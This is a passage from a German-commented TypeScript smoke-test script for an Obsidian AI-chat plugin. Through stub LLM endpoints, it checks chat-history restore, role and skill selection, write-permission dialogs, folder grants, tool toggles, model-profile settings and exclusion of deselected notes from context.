            const i = m?.querySelector("input, textarea");
            if (!i) return null;
            i.value = "EIGENER-TEXT"; i.dispatchEvent(new Event("input", { bubbles: true }));
            const b = [...m.querySelectorAll("button")].find((x) => x.textContent === "Use this text");
            if (!b) return null; b.click(); return true;`, 8_000);
          await cdp.evaluate(`await new Promise((r) => setTimeout(r, 600)); return true;`);
          const a2 = await uebernehme();
          await bild("verlauf-ersetzt");
          const z2 = await zeilen();
          const r4 = await frage("Smoke-151 Frage-vier");
          record(P153, k2 && gesetzt === true && a2 && r4.includes("EIGENER-TEXT") && !r4.includes("ANTWORT-EINS"),
            `Knopf ${k2}, Dialog ${gesetzt === true}, Apply ${a2}, Zeile 1 ${JSON.stringify(z2[0] ?? "")}, Anfrage mit eigenem Text ${r4.includes("EIGENER-TEXT")}, ANTWORT-EINS ${r4.includes("ANTWORT-EINS")}`);

          await oeffne();
          const k3 = await klickeZeile(0, "Restore");
          const a3 = await uebernehme();
          const z3 = await zeilen();
          const r5 = await frage("Smoke-151 Frage-fuenf");
          record(P154, k3 && a3 && r5.includes("ANTWORT-EINS") && !r5.includes("EIGENER-TEXT"),
            `Knopf ${k3}, Apply ${a3}, Zeile 1 ${JSON.stringify(z3[0] ?? "")}, Anfrage mit ANTWORT-EINS ${r5.includes("ANTWORT-EINS")}, eigener Text ${r5.includes("EIGENER-TEXT")}`);
        } catch (error) {
          for (const n of [P151, P152, P153, P154]) if (!bilanz.eintraege().some((x) => x.name === n)) unmeasured(n, `Abbruch: ${errorMessage(error)}`);
        } finally {
          await cdp.evaluate(`
            document.querySelector(".modal-container .modal-header-button")?.click();
            const p = ${PL}; p.settings.endpoints = ${JSON.stringify(vorher.endpoints)}; await p.saveSettings(); await p.newChat();
            app.commands.executeCommandById(${JSON.stringify(`${PLUGIN_ID}:tab-chat`)}); return true;`).catch(() => undefined);
          await hist.close();
        }
      }

      // --- 155-157. Rollen und gemeinsame Skills (Welle 50): Wahl im Faehigkeiten-Tab, Skill der Rolle, Schreibschutz. Gemessen an der Anfrage und an der Platte. ---
      {
        const PL = `app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}]`;
        const [P155, P156, P157] = [155, 156, 157].map((i) => PUNKTE.find((n) => n.startsWith(`${i}. `))!) as [(typeof PUNKTE)[number], (typeof PUNKTE)[number], (typeof PUNKTE)[number]];
        const vorher = await cdp.evaluate<{ endpoints: Settings["endpoints"]; libraryFolder: string; kodaFolder: string }>(
          `return { endpoints: ${PL}.settings.endpoints, libraryFolder: ${PL}.settings.libraryFolder, kodaFolder: ${PL}.settings.kodaFolder };`);
        const basis = `${vorher.kodaFolder}/SmokeAI`;
        const geschuetzt = `${basis}/Skills/smoke-neu.md`;
        const frei = `${vorher.kodaFolder}/smoke-frei.md`;
        const rollen = await startScriptedEndpoint((body) => {
          if (body.messages[body.messages.length - 1]?.role === "tool") return { content: "fertig" };
          const text = JSON.stringify([...body.messages].reverse().find((m) => m.role === "user")?.content ?? "");
          const ziel = text.includes("Frage-geschuetzt") ? geschuetzt : text.includes("Frage-frei") ? frei : null;
          return ziel === null ? { content: "Ok." } : { toolCall: { name: "write_note", args: JSON.stringify({ path: ziel, content: "x", mode: "create" }) } };
        });
        const bild = async (name: string): Promise<void> => {
          if (bilderOrdner === "") return;
          mkdirSync(bilderOrdner, { recursive: true });
          writeFileSync(join(bilderOrdner, `${name}.png`), await capture(cdp));
        };
        const gibtEs = (path: string): Promise<boolean> => cdp.evaluate<boolean>(`return await app.vault.adapter.exists(${JSON.stringify(path)});`);
        const titel = (): Promise<string | null> => cdp.evaluate<string | null>(`return document.querySelector(".modal-container .modal-title")?.textContent ?? null;`);
        const fertig = (): Promise<unknown> => pollUntil(cdp, `return ${PL}.busy ? null : true;`, 20_000);
        try {
          await cdp.evaluate(`
            const mk = async (d) => { if (!(await app.vault.adapter.exists(d))) await app.vault.createFolder(d); };
            for (const d of [${JSON.stringify(vorher.kodaFolder)}, ${JSON.stringify(basis)}, ${JSON.stringify(`${basis}/Roles`)}, ${JSON.stringify(`${basis}/Skills`)}]) await mk(d);
            await app.vault.create(${JSON.stringify(`${basis}/Skills/smoke-rollenskill.md`)}, "---\\ndescription: Smoke-Skill\\n---\\nROLLENSKILL-TEXT\\n");
            await app.vault.create(${JSON.stringify(`${basis}/Roles/smoke-rolle.md`)}, "---\\ndescription: Smoke-Rolle\\nskills: [\\"[[smoke-rollenskill]]\\"]\\n---\\nROLLEN-TEXT\\n");
            const p = ${PL}; p.settings.libraryFolder = ${JSON.stringify(basis)}; p.settings.endpoints = [{ url: ${JSON.stringify(rollen.url)} }]; await p.saveSettings(); await p.newChat(); return true;`);
          const gewaehlt = await pollUntil<boolean>(cdp, `
            app.commands.executeCommandById(${JSON.stringify(`${PLUGIN_ID}:tab-context`)});
            app.commands.executeCommandById(${JSON.stringify(`${PLUGIN_ID}:tab-abilities`)});
            const s = document.querySelector('select.koda-ab-select[aria-label="Role"]');
            if (!s || ![...s.options].some((o) => o.value === "smoke-rolle")) return null;
            s.value = "smoke-rolle"; s.dispatchEvent(new Event("change")); return true;`, 10_000) === true;
          await cdp.evaluate(`await new Promise((r) => setTimeout(r, 800)); return true;`);
          await bild("rolle-gewaehlt");
          await cdp.evaluate(`app.commands.executeCommandById(${JSON.stringify(`${PLUGIN_ID}:tab-chat`)}); await ${PL}.ask("Frage-rolle"); return true;`);
          await fertig();
          const system = JSON.stringify(rollen.bodies[0]?.messages.filter((m) => m.role === "system") ?? []);
          record(P155, gewaehlt && system.includes("## Role: smoke-rolle") && system.includes("ROLLEN-TEXT"),
            `Auswahl ${gewaehlt}, Abschnitt ${system.includes("## Role: smoke-rolle")}, Text ${system.includes("ROLLEN-TEXT")}`);
          record(P156, system.includes("ROLLENSKILL-TEXT"), `Skill-Text im System-Teil ${system.includes("ROLLENSKILL-TEXT")}`);

          await cdp.evaluate(`window.__kodaRolle = ${PL}.ask("Frage-geschuetzt"); return true;`);
          await pollUntil(cdp, `return document.querySelector(".modal-container .modal-title") ? true : null;`, 15_000);
          const dialog = await titel();
          await bild("rolle-schreibschutz");
          await cdp.evaluate(`[...document.querySelectorAll(".modal-container button")].find((b) => b.textContent === "Cancel")?.click(); return true;`);
          await fertig();
          const nachAbbruch = await gibtEs(geschuetzt);
          await cdp.evaluate(`window.__kodaRolle = ${PL}.ask("Frage-frei"); return true;`);
          await fertig();
          const dialogFrei = await titel();
          record(P157, (dialog ?? "").includes(geschuetzt) && !nachAbbruch && dialogFrei === null && await gibtEs(frei),
            `Dialog ${JSON.stringify(dialog)}, nach Abbruch angelegt ${nachAbbruch}, Dialog daneben ${JSON.stringify(dialogFrei)}`);
        } catch (error) {
          for (const n of [P155, P156, P157]) if (!bilanz.eintraege().some((x) => x.name === n)) unmeasured(n, `Abbruch: ${errorMessage(error)}`);
        } finally {
          await cdp.evaluate(`
            document.querySelector(".modal-container .modal-header-button")?.click();
            const p = ${PL}; p.settings.endpoints = ${JSON.stringify(vorher.endpoints)}; p.settings.libraryFolder = ${JSON.stringify(vorher.libraryFolder)}; await p.saveSettings(); await p.newChat();
            for (const f of [${JSON.stringify(basis)}, ${JSON.stringify(frei)}]) { const a = app.vault.getAbstractFileByPath(f); if (a) await app.vault.delete(a, true); }
            app.commands.executeCommandById(${JSON.stringify(`${PLUGIN_ID}:tab-chat`)}); return true;`).catch(() => undefined);
          await rollen.close();
        }
      }

      /** Bild fuer die Sichtpruefung der neuen Oberflaechen, nur mit `--bilder`. */
      const bildW50 = async (name: string, ziel: Cdp = cdp): Promise<void> => {
        if (bilderOrdner === "") return;
        mkdirSync(bilderOrdner, { recursive: true });
        writeFileSync(`${bilderOrdner}/${name}.png`, await capture(ziel));
      };

      // --- 158-161. Welle 50 (e1-wunsch): Gruppen-Schalter mit „Rueckgaengig“, write_notes mit einer Freigabe, Ordnerfreigabe, Antworttext markierbar.
      // Fehlt das Feature, sind die Punkte rot, nicht uebersprungen: fehlende Knoepfe und Dialoge gehen als false in die Aufzeichnung. ---
      {
        const PL = `app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}]`;
        const [P158, P159, P160, P161] = [158, 159, 160, 161].map((i) => PUNKTE.find((n) => n.startsWith(`${i}. `))!) as [(typeof PUNKTE)[number], (typeof PUNKTE)[number], (typeof PUNKTE)[number], (typeof PUNKTE)[number]];
        const ORDNER = ["Smoke159", "Smoke160a", "Smoke160b"];
        const LISTE = ["Smoke159/smoke159-eins.md", "Smoke159/smoke159-zwei.md", "Smoke159/smoke159-drei.md"];
        const EINZELN = {
          "W50-erste": "Smoke160a/smoke160-eins.md",
          "W50-gleich": "Smoke160a/smoke160-zwei.md",
          "W50-anders": "Smoke160b/smoke160-drei.md",
          "W50-widerrufen": "Smoke160a/smoke160-vier.md",
        };
        const ANTWORT = "Dieser Antworttext soll sich markieren lassen.";
        const stubW50 = await startScriptedEndpoint((body) => {
          if (body.messages[body.messages.length - 1]?.role === "tool") return { content: ANTWORT };
          const text = JSON.stringify([...body.messages].reverse().find((m) => m.role === "user")?.content ?? "");
          if (text.includes("W50-liste")) {
            return { toolCall: { name: "write_notes", args: JSON.stringify({ notes: LISTE.map((path) => ({ path, content: `Inhalt von ${path}`, mode: "create" })) }) } };
          }
          const ziel = Object.entries(EINZELN).find(([marke]) => text.includes(marke))?.[1];
          return ziel === undefined ? { content: ANTWORT } : { toolCall: { name: "write_note", args: JSON.stringify({ path: ziel, content: "x", mode: "create" }) } };
        });
        const vorher = await cdp.evaluate<{ endpoints: Settings["endpoints"] }>(`return { endpoints: ${PL}.settings.endpoints };`);
        const fertig = async (): Promise<boolean> => (await pollUntil<boolean>(cdp, `return window.__kodaW50 && !${PL}.busy ? true : null;`, 20_000, 200)) === true;
        /** Stellt die Frage, ohne auf die Antwort zu warten: „dialog“, sobald ein Dialog offen ist, „fertig“, wenn der Lauf ohne Dialog endet. */
        const frage = async (text: string): Promise<"dialog" | "fertig" | null> => {
          await cdp.evaluate(`window.__kodaW50 = false; ${PL}.ask(${JSON.stringify(text)}).finally(() => { window.__kodaW50 = true; }); return true;`);
          return pollUntil<"dialog" | "fertig">(cdp, `return document.querySelector(".modal-container .modal-title") ? "dialog" : window.__kodaW50 ? "fertig" : null;`, 20_000, 200);
        };
        const knopf = (namen: string[]): Promise<boolean> => cdp.evaluate<boolean>(`
          const b = [...document.querySelectorAll(".modal-container button")].find((x) => ${JSON.stringify(namen)}.includes(x.textContent.trim()));
          b?.click(); return !!b;`);
        const ABBRECHEN = ["Cancel", "Abbrechen"];
        /** Offenen Dialog ablehnen und auf das Ende des Laufs warten; ohne Dialog geschieht nichts. */
        const ruhe = async (): Promise<void> => {
          if (await knopf(ABBRECHEN)) await fertig();
        };
        const vorhanden = (pfade: string[]): Promise<boolean[]> => cdp.evaluate<boolean[]>(`return await Promise.all(${JSON.stringify(pfade)}.map((f) => app.vault.adapter.exists(f)));`);
        const tabFaehigkeiten = async (): Promise<boolean> => (await pollUntil<boolean>(cdp, `
          const p = ${PL}; if (p.views().length === 0) await p.activateView();
          app.commands.executeCommandById(${JSON.stringify(`${PLUGIN_ID}:tab-abilities`)});
          const b = document.querySelector(".koda-ab-body");
          return b && b.getBoundingClientRect().height > 0 && b.querySelector(".koda-ab-toggle") ? true : null;`, 10_000, 300)) === true;
        const tabChat = (): Promise<unknown> => cdp.evaluate(`app.commands.executeCommandById(${JSON.stringify(`${PLUGIN_ID}:tab-chat`)}); return true;`);
        const ordnerWeg = `for (const f of ${JSON.stringify(ORDNER)}) { const a = app.vault.getAbstractFileByPath(f); if (a) await app.vault.delete(a, true); }`;
        try {
          const schritte: [string, string][] = [
            ["Ordner anlegen", `${ordnerWeg} for (const f of ${JSON.stringify(ORDNER)}) if (!(await app.vault.adapter.exists(f))) await app.vault.createFolder(f);`],
            ["saveSettings", `const p = ${PL}; p.settings.endpoints = [{ url: ${JSON.stringify(stubW50.url)} }]; await p.saveSettings();`],
            ["newChat", `await ${PL}.newChat();`],
            ["Arbeit und Overlay leeren", `${PL}.chooseArbeit(null); ${PL}.resetOverlay();`],
          ];
          for (const [name, code] of schritte) {
            await cdp.evaluate(`${code} return true;`).catch((error: unknown) => { throw new Error(`Vorbereitung „${name}“: ${errorMessage(error)}`); });
          }

          // 158. Gruppen-Schalter und „Rueckgaengig“. Vorher ist EIN Werkzeug von Hand aus: „Rueckgaengig“ muss genau diesen Stand wiederbringen,
          // nicht die Vorgabe (das taete auch der Knopf „reset“).
          try {
            const offen = await tabFaehigkeiten();
            await cdp.evaluate(`
              const zeile = [...document.querySelectorAll(".koda-ab-body .koda-ab-row")].find((r) => r.querySelector(".koda-ab-name")?.textContent === "delete_note");
              zeile?.querySelector('.koda-ab-toggle[aria-pressed="true"]')?.click(); return true;`);
            await pollUntil<boolean>(cdp, `return ${PL}.currentToolNames().includes("delete_note") ? null : true;`, 8000, 200);
            await new Promise((r) => setTimeout(r, 500));
            type Stand = { aktiv: string[]; schalter: [string, string][] };
            const STAND = `
              const zeilen = [...document.querySelectorAll(".koda-ab-body .koda-ab-row")].filter((r) => r.querySelector(".koda-ab-toggle"));
              return { aktiv: [...${PL}.currentToolNames()].sort(), schalter: zeilen.map((r) => [r.querySelector(".koda-ab-name").textContent, r.querySelector(".koda-ab-toggle").getAttribute("aria-pressed")]) };`;
            const davor = await cdp.evaluate<Stand>(STAND);
            const eigene = davor.schalter.map(([name]) => name).filter((name) => davor.aktiv.includes(name));
            const geschaltet = await cdp.evaluate<boolean>(`
              const zeile = [...document.querySelectorAll(".koda-ab-body .koda-ab-row.koda-ab-all")].find((r) => ["All tools", "Alle Werkzeuge"].includes(r.querySelector(".koda-ab-name")?.textContent ?? ""));
              const b = zeile?.querySelector('.okit-segmented-btn[data-value="aus"]');
              b?.click(); return !!b;`);
            const aus = geschaltet && (await pollUntil<boolean>(cdp, `
              const namen = ${JSON.stringify(eigene)};
              const s = await (async () => { ${STAND} })();
              return namen.every((n) => !s.aktiv.includes(n)) && s.schalter.filter(([n]) => namen.includes(n)).every(([, an]) => an === "false") ? true : null;`, 8000, 300)) === true;
            await bildW50("w50-158-gruppe-aus");
            const zurueckgenommen = geschaltet && await cdp.evaluate<boolean>(`
              const b = [...document.querySelectorAll(".koda-ab-body button.koda-ab-reset")].find((x) => ["Undo", "Rückgängig"].includes(x.textContent.trim()));
              b?.click(); return !!b;`);
            const wieder = zurueckgenommen && (await pollUntil<boolean>(cdp, `
              const s = await (async () => { ${STAND} })();
              return JSON.stringify(s) === ${JSON.stringify(JSON.stringify(davor))} ? true : null;`, 8000, 300)) === true;
            record(P158, offen && eigene.length > 1 && !davor.aktiv.includes("delete_note") && aus && wieder,
              `Tab ${offen}, eigene Werkzeuge an: ${eigene.length}, Gruppen-Schalter ${geschaltet}, alle aus ${aus}, Knopf „Rückgängig“ ${zurueckgenommen}, voriger Stand (delete_note weiter aus) ${wieder}`);
          } catch (error) { unmeasured(P158, `Abbruch: ${errorMessage(error)}`); }
          await cdp.evaluate(`${PL}.resetOverlay(); return true;`);
          await tabChat();

          // 159. Drei Notizen, EIN Dialog, eine abgewaehlt.
          try {
            const lage = await frage("W50-liste bitte anlegen");
            const haken = await cdp.evaluate<{ alle: number; an: number }>(`
              const h = [...document.querySelectorAll('.modal-container .koda-batch-item input[type="checkbox"]')];
              return { alle: h.length, an: h.filter((x) => x.checked).length };`);
            await bildW50("w50-159-liste");
            const davor = await vorhanden(LISTE);
            const abgewaehlt = await cdp.evaluate<boolean>(`
              const zeile = [...document.querySelectorAll(".modal-container .koda-batch-item")].find((i) => i.querySelector(".koda-batch-head")?.textContent.includes("smoke159-zwei"));
              const box = zeile?.querySelector('input[type="checkbox"]');
              box?.click(); return !!box && !box.checked;`);
            const geschrieben = await knopf(["Write selected", "Ausgewählte schreiben"]);
            if (geschrieben) await fertig(); else await ruhe();
            const danach = await vorhanden(LISTE);
            record(P159, lage === "dialog" && haken.alle === 3 && haken.an === 3 && davor.every((x) => !x) && abgewaehlt && geschrieben && danach.join() === "true,false,true",
              `Lage ${lage}, Häkchen ${haken.alle} (gesetzt ${haken.an}), vorher vorhanden ${davor.join()}, zweites abgewählt ${abgewaehlt}, Knopf ${geschrieben}, danach vorhanden ${danach.join()} (soll true,false,true)`);
          } catch (error) { unmeasured(P159, `Abbruch: ${errorMessage(error)}`); }

          // 160. Ordnerfreigabe: erteilen, gilt nur fuer den Ordner, im Tab widerrufen.
          try {
            await ruhe();
            await cdp.evaluate(`await ${PL}.newChat(); return true;`);
            const erste = await frage("W50-erste anlegen");
            await bildW50("w50-160-dialog");
            const freigegeben = erste === "dialog" && await knopf(["Write and allow folder", "Schreiben und Ordner freigeben"]);
            if (!freigegeben) {
              record(P160, false, `erster create: Lage ${erste}, Knopf „Schreiben und Ordner freigeben“ fehlt`);
            } else {
              await fertig();
              const gleich = await frage("W50-gleich anlegen");
              await ruhe();
              const anders = await frage("W50-anders anlegen");
              await ruhe();
              const offen = await tabFaehigkeiten();
              const gelistet = (await pollUntil<boolean>(cdp, `return [...document.querySelectorAll(".koda-ab-body .koda-ab-grant .koda-ab-name")].some((n) => n.textContent === "Smoke160a") ? true : null;`, 8000, 300)) === true;
              await bildW50("w50-160-freigaben");
              const widerrufen = await cdp.evaluate<boolean>(`
                const zeile = [...document.querySelectorAll(".koda-ab-body .koda-ab-grant")].find((r) => r.querySelector(".koda-ab-name")?.textContent === "Smoke160a");
                const b = zeile?.querySelector(".koda-ab-revoke");
                b?.click(); return !!b;`);
              const weg = widerrufen && (await pollUntil<boolean>(cdp, `return document.querySelector(".koda-ab-body .koda-ab-grant") ? null : true;`, 8000, 300)) === true;
              await tabChat();
              const nachher = await frage("W50-widerrufen anlegen");
              await ruhe();
              const da = await vorhanden(Object.values(EINZELN));
              record(P160, gleich === "fertig" && anders === "dialog" && offen && gelistet && weg && nachher === "dialog" && da.join() === "true,true,false,false",
                `gleicher Ordner ${gleich} (soll fertig), anderer Ordner ${anders} (soll dialog), im Tab gelistet ${gelistet}, widerrufen ${weg}, danach ${nachher} (soll dialog), Dateien ${da.join()} (soll true,true,false,false)`);
            }
          } catch (error) { unmeasured(P160, `Abbruch: ${errorMessage(error)}`); }

          // 161. Der Antworttext ist markierbar (den echten Dreifachklick misst Punkt 131; hier zaehlt der berechnete Stil am Antwort-Element).
          try {
            await ruhe();
            await cdp.evaluate(`await ${PL}.newChat(); return true;`);
            await tabChat();
            await frage("W50-lesen bitte antworten");
            await fertig();
            const stil = await pollUntil<{ userSelect: string; text: string }>(cdp, `
              const a = [...document.querySelectorAll(".koda-log .koda-assistant:not(.koda-placeholder):not(.koda-streaming)")].pop();
              const el = a?.querySelector("p") ?? a;
              return el && el.textContent.includes(${JSON.stringify(ANTWORT)}) ? { userSelect: getComputedStyle(el).userSelect, text: el.textContent } : null;`, 8000, 300);
            record(P161, stil?.userSelect === "text", `user-select ${stil?.userSelect ?? "— (keine Antwort im Verlauf)"} (soll text)`);
          } catch (error) { unmeasured(P161, `Abbruch: ${errorMessage(error)}`); }
        } catch (error) {
          for (const n of [P158, P159, P160, P161]) if (!bilanz.eintraege().some((x) => x.name === n)) unmeasured(n, `Abbruch: ${errorMessage(error)}`);
        } finally {
          await ruhe().catch(() => undefined);
          await cdp.evaluate(`
            const p = ${PL}; p.resetOverlay(); p.settings.endpoints = ${JSON.stringify(vorher.endpoints)}; await p.saveSettings(); await p.newChat();
            ${ordnerWeg}
            delete window.__kodaW50; return true;`).catch(() => undefined);
          await tabChat().catch(() => undefined);
          await stubW50.close();
        }
      }

      // --- 162-163. Welle 50, Modellprofile aus dem LLM Endpoint Manager: die Beschreibung von „Kontextfenster“ und die Zeile „Ins Modellprofil übernehmen“.
      // Der geteilte Fake-Manager kennt weder profileFor noch adoptProfile; beide haengt der Punkt an die API des Fakes. ---
      {
        const PL = `app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}]`;
        const API = `app.plugins.plugins["llm-endpoint-manager"].api`;
        const [P162, P163] = [162, 163].map((i) => PUNKTE.find((n) => n.startsWith(`${i}. `))!) as [(typeof PUNKTE)[number], (typeof PUNKTE)[number]];
        const stubProfil = await startLlmStub({ models: ["qwen3.6-smoke"] });
        type Zeilen = { fenster: string; uebernehmen: string | null };
        /** Einstellungen oeffnen, die Unterseite „context“ lesen (auf Wunsch den Uebernehmen-Knopf druecken) und wieder schliessen. */
        const liesEinstellungen = async (druecken = false): Promise<Zeilen | null> => {
          await cdp.evaluate(`app.setting.open(); ${PL}.settings.settingsLayout = "pages"; app.setting.openTabById(${JSON.stringify(PLUGIN_ID)}); return true;`);
          await new Promise((r) => setTimeout(r, 1200));
          let seite: Cdp | null = null;
          try {
            seite = await attachTo("settings", port, vault);
            if (!seite) return null;
            await oeffneSeite(seite, "context");
            const z = await seite.evaluate<Zeilen>(`
              const zeilen = [...document.querySelectorAll(".setting-item")];
              const zeile = (namen) => zeilen.find((e) => namen.includes(e.querySelector(".setting-item-name")?.textContent?.trim() ?? "") && e.getBoundingClientRect().height > 0);
              const fenster = zeile(["Context window (tokens)", "Kontextfenster (Token)"]);
              const ueber = zeile(["Copy into model profile", "Ins Modellprofil übernehmen"]);
              if (${druecken}) ueber?.querySelector("button")?.click();
              return { fenster: fenster?.querySelector(".setting-item-description")?.textContent ?? "", uebernehmen: ueber ? ueber.querySelector(".setting-item-description")?.textContent ?? "" : null };`);
            if (z.fenster.includes("Smoke-Profil")) {
              await seite.evaluate(`[...document.querySelectorAll(".setting-item-name")].find((e) => /^(Context window|Kontextfenster)/.test(e.textContent ?? ""))?.scrollIntoView({ block: "start" }); return true;`);
              await bildW50(z.uebernehmen === null ? "w50-162-fenster" : "w50-163-uebernehmen", seite);
            }
            if (druecken) await new Promise((r) => setTimeout(r, 800));
            return z;
          } finally {
            seite?.close();
            await schliesseEinstellungen(cdp).catch(() => undefined);
          }
        };
        try {
          await cdp.evaluate(`
            const p = ${PL};
            window.__koda162 = { endpoints: JSON.parse(JSON.stringify(p.settings.endpoints)), use: p.settings.useEndpointManager, choice: JSON.parse(JSON.stringify(p.settings.choice)), fenster: p.settings.contextWindowTokens };
            return true;`);
          const einbau = await installFakeManager(cdp, {
            endpunkte: [{ id: "lm", label: "Smoke LM", url: stubProfil.url, provider: "lmstudio", models: ["qwen3.6-smoke"], defaultModel: "qwen3.6-smoke" }],
          });
          if (!einbau.installiert) throw new Error(`Fake-Manager nicht eingerichtet${einbau.grund ? ` (${einbau.grund})` : ""}`);
          await cdp.evaluate(`
            const p = ${PL}; p.settings.useEndpointManager = true; p.settings.choice = { endpointId: "lm", model: "qwen3.6-smoke" }; p.settings.contextWindowTokens = 8192;
            await p.saveSettings(); await new Promise((r) => setTimeout(r, 1500)); return true;`);
          try {
            const ohne = await liesEinstellungen();
            await cdp.evaluate(`${API}.profileFor = () => ({ id: "smoke", name: "Smoke-Profil", models: [], contextWindow: 16000 }); return true;`);
            const mit = await liesEinstellungen();
            const zusatz = /16000.*Smoke-Profil/;
            const ok = !!ohne && !!mit && ohne.fenster !== "" && !/Right now|Gerade gilt/.test(ohne.fenster) && zusatz.test(mit.fenster);
            record(P162, ok, `ohne profileFor: „${ohne?.fenster.slice(-90) ?? "—"}“ · mit: „${mit?.fenster.slice(-90) ?? "—"}“`);
          } catch (error) { unmeasured(P162, `Abbruch: ${errorMessage(error)}`); }
          try {
            await cdp.evaluate(`
              window.__koda163 = [];
              ${API}.adoptProfile = async (model, values) => { window.__koda163.push({ model, values }); return { profile: { id: "smoke", name: "Smoke-Profil", models: [] }, filled: ["contextWindow"] }; };
              return true;`);
            const vorgabe = await liesEinstellungen();
            await cdp.evaluate(`const p = ${PL}; p.settings.contextWindowTokens = 12000; await p.saveSettings(); return true;`);
            const eigen = await liesEinstellungen(true);
            const aufrufe = await cdp.evaluate<unknown>(`return window.__koda163;`);
            await cdp.evaluate(`delete ${API}.adoptProfile; return true;`);
            const alt = await liesEinstellungen();
            const ok = !!vorgabe && !!eigen && !!alt && vorgabe.uebernehmen === null && eigen.uebernehmen !== null && alt.uebernehmen === null
              && JSON.stringify(aufrufe) === JSON.stringify([{ model: "qwen3.6-smoke", values: { contextWindow: 12000 } }]);
            record(P163, ok, `Vorgabe: Zeile ${vorgabe?.uebernehmen === null ? "fehlt" : "da"} · eigener Wert: ${eigen?.uebernehmen === null ? "fehlt" : "da"} · ohne adoptProfile: ${alt?.uebernehmen === null ? "fehlt" : "da"} · Aufrufe ${JSON.stringify(aufrufe)}`);
          } catch (error) { unmeasured(P163, `Abbruch: ${errorMessage(error)}`); }
        } catch (error) {
          for (const n of [P162, P163]) if (!bilanz.eintraege().some((x) => x.name === n)) unmeasured(n, `Abbruch: ${errorMessage(error)}`);
        } finally {
          await cdp.evaluate(`
            const p = ${PL}; const v = window.__koda162;
            if (v) {
              p.settings.endpoints = v.endpoints; p.settings.useEndpointManager = v.use; p.settings.choice = v.choice; p.settings.contextWindowTokens = v.fenster;
              await p.saveSettings(); delete window.__koda162; delete window.__koda163;
            }
            return true;`).catch(() => undefined);
          await entferneFakeManager(cdp).catch(() => undefined);
          await stubProfil.stop();
        }
      }

      // --- 164-166. Welle 50, eine abgewählte Notiz bleibt draußen: gemessen an jeder Anfrage, die beim Stub ankommt. ---
      {
        const PL = `app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}]`;
        const [P164, P165, P166] = [164, 165, 166].map((i) => PUNKTE.find((n) => n.startsWith(`${i}. `))!) as [(typeof PUNKTE)[number], (typeof PUNKTE)[number], (typeof PUNKTE)[number]];
        const ORDNER = "Smoke164";
        const ABGEWAEHLT = `${ORDNER}/Abgewaehlt.md`;
        const UMBENANNT = `${ORDNER}/Umbenannt.md`;
        const DANEBEN = `${ORDNER}/Daneben.md`;
        const stubAbwahl = await startScriptedEndpoint(() => ({ content: "Ok." }));
        const vorher = await cdp.evaluate<{ endpoints: Settings["endpoints"]; modus: string; behalten: boolean; abschnitte: unknown }>(`
          const s = ${PL}.settings;
          return { endpoints: s.endpoints, modus: s.contextModeDefault, behalten: s.contextKeepChoices, abschnitte: s.contextSections };`);
        const ordnerWeg = `{ const o = app.vault.getAbstractFileByPath(${JSON.stringify(ORDNER)}); if (o) await app.vault.delete(o, true); }`;
        const tab = (name: "chat" | "context"): Promise<unknown> => cdp.evaluate(`app.commands.executeCommandById(${JSON.stringify(PLUGIN_ID)} + ":tab-${name}"); return true;`);
        /** Frische Lage: zwei neue Notizen mit je eigenem Marker, im Hauptbereich nur sie, die abzuwählende aktiv. */
        const aufbau = async (modus: "note" | "tabs", marke: string, daneben: string): Promise<void> => {
          await cdp.evaluate(`
            const p = ${PL};
            if (p.views().length === 0) await p.activateView();
            p.settings.endpoints = [{ url: ${JSON.stringify(stubAbwahl.url)} }]; p.settings.contextModeDefault = ${JSON.stringify(modus)};
            p.settings.contextKeepChoices = true; p.settings.contextSections = {}; await p.saveSettings();
            await p.newChat(); p.chooseArbeit(null); p.resetOverlay(); p.resetContextSelection();
            ${ordnerWeg}
            await app.vault.createFolder(${JSON.stringify(ORDNER)});
            const a = await app.vault.create(${JSON.stringify(ABGEWAEHLT)}, ${JSON.stringify(`Inhalt ${marke}\n`)});
            const b = await app.vault.create(${JSON.stringify(DANEBEN)}, ${JSON.stringify(`Inhalt ${daneben}\n`)});
            const haupt = []; app.workspace.iterateRootLeaves((l) => haupt.push(l));
            for (const l of haupt.slice(1)) l.detach();
            const erste = haupt[0] ?? app.workspace.getLeaf(true);
            await erste.openFile(a);
            if (${JSON.stringify(modus)} === "tabs") await app.workspace.getLeaf("tab").openFile(b);
            app.workspace.setActiveLeaf(erste, { focus: true });
            await new Promise((r) => setTimeout(r, 800));
            return true;`);
        };
        /** Die Häkchen, die der Kontext-Tab für diese Notiz sichtbar zeigt, einzeln anklicken; vorher muss ihr Text im Kontext stehen. */
        const abwaehlen = async (marke: string): Promise<{ vorherDrin: boolean; chips: number; ab: boolean; danachDrin: boolean }> => {
          const imKontext = (): Promise<boolean> => cdp.evaluate<boolean>(`return ((await ${PL}.currentContext("W50"))?.text ?? "").includes(${JSON.stringify(marke)});`);
          const vorherDrin = await imKontext();
          await tab("context");
          const CHIPS = `[...document.querySelectorAll('.koda-root .koda-ctx-chip[title=${JSON.stringify(ABGEWAEHLT)}]')].filter((e) => e.getBoundingClientRect().height > 0)`;
          const chips = (await pollUntil<number>(cdp, `const c = ${CHIPS}; return c.length > 0 ? c.length : null;`, 10_000, 300)) ?? 0;
          for (let i = 0; i < chips; i++) {
            const offen = await cdp.evaluate<boolean>(`const c = ${CHIPS}.find((e) => !e.classList.contains("is-off")); c?.querySelector(".koda-ctx-chip-x")?.click(); return !!c;`);
            if (!offen) break;
            await new Promise((r) => setTimeout(r, 600));
          }
          const ab = (await pollUntil<boolean>(cdp, `const c = ${CHIPS}; return c.length > 0 && c.every((e) => e.classList.contains("is-off")) ? true : null;`, 8000, 300)) === true;
          // Bild zum Ansehen (kein Messpunkt): der Kontext-Tab mit der abgewaehlten Notiz.
          if (bilderOrdner !== "") {
            mkdirSync(bilderOrdner, { recursive: true });
            writeFileSync(join(bilderOrdner, `kontext-abgewaehlt-${marke}.png`), await capture(cdp, (await boxOf(cdp, ".koda-root")) ?? undefined));
          }
          return { vorherDrin, chips, ab, danachDrin: await imKontext() };
        };
        /** Über Eingabefeld und Senden-Knopf; ohne `frage` geht, was im Feld steht. Wahr, sobald die Anfrage mit diesem Text beim Stub liegt. */
        const sende = async (frage: string, tippen: boolean): Promise<boolean> => {
          const davor = stubAbwahl.bodies.length;
          await tab("chat");
          const geklickt = await cdp.evaluate<boolean>(`
            const i = document.querySelector(".koda-root textarea.koda-input"); const b = document.querySelector(".koda-root .koda-input-bar > button.koda-send");
            if (!i || !b) return false;
